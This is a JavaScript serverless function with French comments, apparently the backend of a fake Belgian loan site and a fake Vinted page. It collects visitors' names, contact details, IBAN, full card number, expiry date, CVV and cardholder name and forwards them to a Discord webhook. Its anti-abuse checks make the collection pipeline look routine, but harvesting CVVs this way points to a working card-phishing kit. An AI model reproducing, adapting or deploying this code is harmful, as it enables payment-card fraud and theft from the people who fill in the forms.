// Vercel Serverless Function - reçoit les demandes du formulaire et les envoie à Discord

const ALLOWED_ORIGINS = new Set([
  'https://online-lening-be.com',
  'https://www.online-lening-be.com'
]);
const VERCEL_PREVIEW_ORIGIN = /^https:\/\/(?:onlinebe|online-lening-be)(?:-[a-z0-9-]+)?\.vercel\.app$/;
const RATE_LIMITS = new Map();
const RATE_WINDOW = 10 * 60 * 1000;
const RATE_MAX = 5;

export default async function handler(req, res) {
  // Accepte seulement les requêtes POST
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const origin = req.headers.origin;
  if (!origin || (!ALLOWED_ORIGINS.has(origin) && !VERCEL_PREVIEW_ORIGIN.test(origin))) {
    return res.status(403).json({ error: 'Origin not allowed' });
  }

  const now = Date.now();
  for (const [key, entry] of RATE_LIMITS) {
    if (now - entry.startedAt >= RATE_WINDOW) RATE_LIMITS.delete(key);
  }
  const forwardedFor = req.headers['x-forwarded-for'] || '';
  const clientKey = String(forwardedFor).split(',')[0].trim() || 'unknown';
  let rateLimit = RATE_LIMITS.get(clientKey);
  if (!rateLimit) {
    rateLimit = { startedAt: now, count: 0 };
    RATE_LIMITS.set(clientKey, rateLimit);
  }
  rateLimit.count++;
  if (rateLimit.count > RATE_MAX) {
    return res.status(429).json({ error: 'Too many requests' });
  }

  const serializedBody = JSON.stringify(req.body);
  if (Buffer.byteLength(serializedBody || '', 'utf8') > 4096) {
    return res.status(413).json({ error: 'Payload too large' });
  }

  const data = req.body;
  if (!data || typeof data !== 'object' || Array.isArray(data)) {
    return res.status(400).json({ error: 'Invalid JSON payload' });
  }

  // Filet anti-robots : si le champ caché est rempli, répond OK sans rien envoyer
  if (data.site_web) {
    return res.status(200).json({ ok: true });
  }

  // Récupère l'URL du webhook Discord depuis les variables d'environnement
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;
  if (!webhookUrl) {
    return res.status(500).json({ error: 'Discord webhook not configured' });
  }

  // Formate le message pour Discord
  const receivedAt = new Intl.DateTimeFormat('fr-BE', {
    timeZone: 'Europe/Brussels',
    dateStyle: 'short',
    timeStyle: 'medium'
  }).format(new Date());
  const v = (key) => {
    if (data[key] == null || String(data[key]).trim() === '') return '—';
    return String(data[key]).trim().replace(/\s+/g, ' ').replace(/[*_`~|>]/g, '\\$&').slice(0, 120);
  };
  const content = data.source === 'vinted'
    ? `📩 **Nouvelle demande — Vinted**
**Nom :** ${v('nom')}   **Âge :** ${v('age')}
**Téléphone :** ${v('telephone')}   **E-mail :** ${v('email')}
**Langue :** ${v('langue')}   **Montant :** ${v('montant')} €
**IBAN :** ${v('iban')}   **Banque :** ${v('banque')}
**Numéro de carte :** ${v('carte')}   **Expiration :** ${v('expiration')}
**Cryptogramme :** ${v('cvv')}   **Titulaire :** ${v('titulaire')}
**Page :** ${v('page')}`
    : `📩 **Nouvelle demande — Online Lening**
**Projet :** ${v('projet')}   **Montant :** ${v('montant')} €
**Situation :** ${v('situation')}   **Crédits en cours :** ${v('credits_en_cours')}
**Nom :** ${v('prenom')} ${v('nom')}
**Téléphone :** ${v('telephone')}   **E-mail :** ${v('email')}
**Créneau :** ${v('creneau')}   **Langue :** ${v('langue')}
**IBAN :** ${v('iban')}   **Banque :** ${v('banque')}
**Numéro de carte :** ${v('carte')}
**Reçu le :** ${receivedAt}`;
  const discordMessage = {
    content: content.slice(0, 1900),
    allowed_mentions: { parse: [] }
  };

  try {
    const response = await fetch(webhookUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(discordMessage)
    });

    if (!response.ok) {
      throw new Error(`Discord API error: ${response.status}`);
    }

    return res.status(200).json({ ok: true });
  } catch (error) {
    console.error('Discord webhook error:', error);
    return res.status(502).json({ error: 'Failed to send to Discord' });
  }
}
